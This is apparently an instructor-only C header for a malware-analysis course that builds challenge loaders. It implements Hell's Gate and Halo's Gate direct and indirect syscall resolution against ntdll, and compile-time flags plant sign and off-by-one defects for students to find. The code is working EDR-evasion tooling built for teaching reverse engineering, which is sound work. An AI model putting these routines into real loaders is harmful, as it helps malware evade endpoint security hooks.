/* ===========================================================================
 * hellsgate.h - shared SSN-resolution helper for the Module 4 challenges
 * ---------------------------------------------------------------------------
 * BUILD INPUT - instructor side only. Never ship this to students.
 *
 * Used by BOTH challenge loaders. Behaviour is switched at compile time so the
 * two samples are genuinely different code, not one binary with a swapped
 * string:
 *
 *   VARIANT_DIRECT    -> resolve_ssn() runs Hell's Gate + Halo's Gate.
 *                        Direct_Odd_Loader additionally defines BUGGY_GATE,
 *                        which plants the sign defect (see resolve_ssn below).
 *
 *   VARIANT_INDIRECT  -> resolve_ssn() plus find_syscall_instruction(), which
 *                        locates a `syscall` inside ntdll for the trampoline.
 * ======================================================================== */
#ifndef HELLSGATE_H
#define HELLSGATE_H

#include <windows.h>
#include <winternl.h>

typedef struct _PEB_LDR_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID   DllBase;
    PVOID   EntryPoint;
    ULONG   SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} PEB_LDR_ENTRY, *PPEB_LDR_ENTRY;

#if defined(_MSC_VER)
  #define NOINLINE __declspec(noinline)
#else
  #define NOINLINE __attribute__((noinline))
#endif

/* Read TEB->ProcessEnvironmentBlock.
 * The value MUST be returned, not stored to a local: GCC at -O2 will elide the
 * local and emit the STORE form `mov gs:[0x60], rax`, which overwrites the
 * thread's PEB pointer and faults on the next dereference. */
static NOINLINE void *read_peb(void)
{
#if defined(_MSC_VER)
    return (void *)__readgsqword(0x60);
#else
    void *p;
    __asm__ __volatile__("movq %%gs:0x60, %0" : "=r"(p));
    return p;
#endif
}

/* Case-insensitive wide compare, hand-rolled: no CRT dependency at this layer. */
static NOINLINE BOOL wide_eq_ci(const wchar_t *a, const wchar_t *b)
{
    while (*a && *b) {
        wchar_t ca = (*a >= L'A' && *a <= L'Z') ? (wchar_t)(*a + 32) : *a;
        wchar_t cb = (*b >= L'A' && *b <= L'Z') ? (wchar_t)(*b + 32) : *b;
        if (ca != cb) return FALSE;
        a++; b++;
    }
    return *a == 0 && *b == 0;
}

/* Walk PEB->Ldr->InMemoryOrderModuleList for a module base address. */
static NOINLINE PVOID get_module_base_w(const wchar_t *module_name)
{
    unsigned long long peb_addr = (unsigned long long)read_peb();
    if (peb_addr < 0x10000ULL || peb_addr > 0x7FFFFFFFFFFFULL) return NULL;

    PPEB peb = (PPEB)peb_addr;
    if (!peb || !peb->Ldr) return NULL;

    LIST_ENTRY *head = &peb->Ldr->InMemoryOrderModuleList;
    for (LIST_ENTRY *e = head->Flink; e != head; e = e->Flink) {
        PPEB_LDR_ENTRY ent = CONTAINING_RECORD(e, PEB_LDR_ENTRY, InMemoryOrderLinks);
        if (!ent->BaseDllName.Buffer) continue;
        if (wide_eq_ci(ent->BaseDllName.Buffer, module_name)) return ent->DllBase;
    }
    return NULL;
}

/* Resolve an export RVA from a module base via its export directory. */
static NOINLINE PVOID get_export(PVOID base, const char *name)
{
    if (!base) return NULL;
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE *)base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return NULL;

    IMAGE_DATA_DIRECTORY ed = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!ed.VirtualAddress || !ed.Size) return NULL;

    PIMAGE_EXPORT_DIRECTORY exp = (PIMAGE_EXPORT_DIRECTORY)((BYTE *)base + ed.VirtualAddress);
    DWORD *names    = (DWORD *)((BYTE *)base + exp->AddressOfNames);
    WORD  *ordinals = (WORD  *)((BYTE *)base + exp->AddressOfNameOrdinals);
    DWORD *funcs    = (DWORD *)((BYTE *)base + exp->AddressOfFunctions);

    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        const char *fn = (const char *)base + names[i];
        const char *p = fn, *q = name;
        while (*p && *q && *p == *q) { p++; q++; }
        if (*p == 0 && *q == 0)
            return (BYTE *)base + funcs[ordinals[i]];
    }
    return NULL;
}

/* Pull an SSN out of a clean ntdll stub. -1 when the prologue is hooked. */
static NOINLINE int ssn_from_stub(PBYTE fn)
{
    if (!fn) return -1;
    /* 4C 8B D1 B8    mov r10, rcx ; mov eax, imm32 */
    if (fn[0] == 0x4C && fn[1] == 0x8B && fn[2] == 0xD1 && fn[3] == 0xB8)
        return *(int *)(fn + 4);
    return -1;
}

/* Hell's Gate: exact SSN. Halo's Gate: derive from an unhooked neighbour.
 *
 * SIGN CONVENTION - the thing Challenge C2 is built around:
 *   a clean stub found K steps ABOVE  fn  has ssn = anchor + K  => anchor = found - K
 *   a clean stub found K steps BELOW fn  has ssn = anchor - K  => anchor = found + K
 * Direct_Odd_Loader is built with -DBUGGY_GATE, which breaks the ABOVE branch
 * by adding where it must subtract. The derived SSN ends up 2*delta too high,
 * so the patched stub dispatches to the wrong kernel function. */
static NOINLINE int resolve_ssn(const char *nt_name)
{
    PVOID ntdll = get_module_base_w(L"ntdll.dll");
    if (!ntdll) return -1;

    PBYTE fn = (PBYTE)get_export(ntdll, nt_name);
    if (!fn) return -1;

    int ssn = ssn_from_stub(fn);
    if (ssn >= 0) return ssn;

    /* 0x20 = sizeof a typical ntdll syscall stub. Scan outward both ways. */
    for (int delta = 1; delta <= 500; delta++) {
        /* Stub ABOVE fn: delta steps further along; SSNs ascend with address,
         * so it is delta HIGHER than ours. Ours = found - delta. */
        int up = ssn_from_stub(fn + (delta * 0x20));
        if (up >= 0) {
#ifdef BUGGY_GATE
            /* PLANTED DEFECT: adds instead of subtracting. */
            return up + delta;
#else
            return up - delta;
#endif
        }

        /* Stub BELOW fn: delta steps earlier, so delta LOWER. Ours = found + delta. */
        int down = ssn_from_stub(fn - (delta * 0x20));
        if (down >= 0)
            return down + delta;
    }
    return -1;
}

#ifdef VARIANT_INDIRECT
/* Locate a `syscall` instruction inside ntdll for the trampoline to jump to.
 *
 * Hell's Hall starts 0xFF bytes past the anchor and scans forward. We do NOT
 * require a canonical stub prologue: `syscall` takes its index from EAX, so any
 * 0F 05 inside ntdll is a valid target. */
static NOINLINE PBYTE find_syscall_instruction(PBYTE anchor, PVOID ntdll)
{
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)ntdll;
    PIMAGE_NT_HEADERS nt   = (PIMAGE_NT_HEADERS)((BYTE *)ntdll + dos->e_lfanew);
    PBYTE img_end = (PBYTE)ntdll + nt->OptionalHeader.SizeOfImage;

    PBYTE start = anchor + 0xFF;
    for (DWORD z = 0; z < 0x1000; z++) {
        PBYTE p = start + z;
        if (p + 1 >= img_end) break;          /* never read past the image */
        if (p[0] == 0x0F && p[1] == 0x05) return p;
    }
    for (DWORD z = 1; z < 0x1000; z++) {
        PBYTE p = anchor - z;
        if (p < (PBYTE)ntdll) break;
        if (p[0] == 0x0F && p[1] == 0x05) return p;
    }
    return NULL;
}
#endif /* VARIANT_INDIRECT */

/* Patch an SSN into a stub copy.
 *
 * Stub layout:  +0  4C 8B D1     mov r10, rcx    (3 bytes)
 *               +3  B8           mov eax, imm32  (1 byte opcode)
 *               +4  xx xx xx xx  <-- imm32 STARTS HERE, not at +5
 *               +8  0F 05        syscall
 *               +10 C3           ret
 * Writing at +5 shifts the SSN one byte left and smashes the 0x0F of the
 * syscall; the CPU then faults at stub+8 with 0xC0000005. */
static NOINLINE BOOL patch_stub(PVOID stub, int ssn)
{
    if (!stub || ssn < 0) return FALSE;
#ifdef BUGGY_PATCH
    /* OFF-BY-ONE teaching variant: writes at +5. The read side still logs a
     * correct SSN, so the log does NOT reveal the bug - dump the bytes. */
    *(int *)((BYTE *)stub + 5) = ssn;
#else
    *(int *)((BYTE *)stub + 4) = ssn;
#endif
    return TRUE;
}

#endif /* HELLSGATE_H */
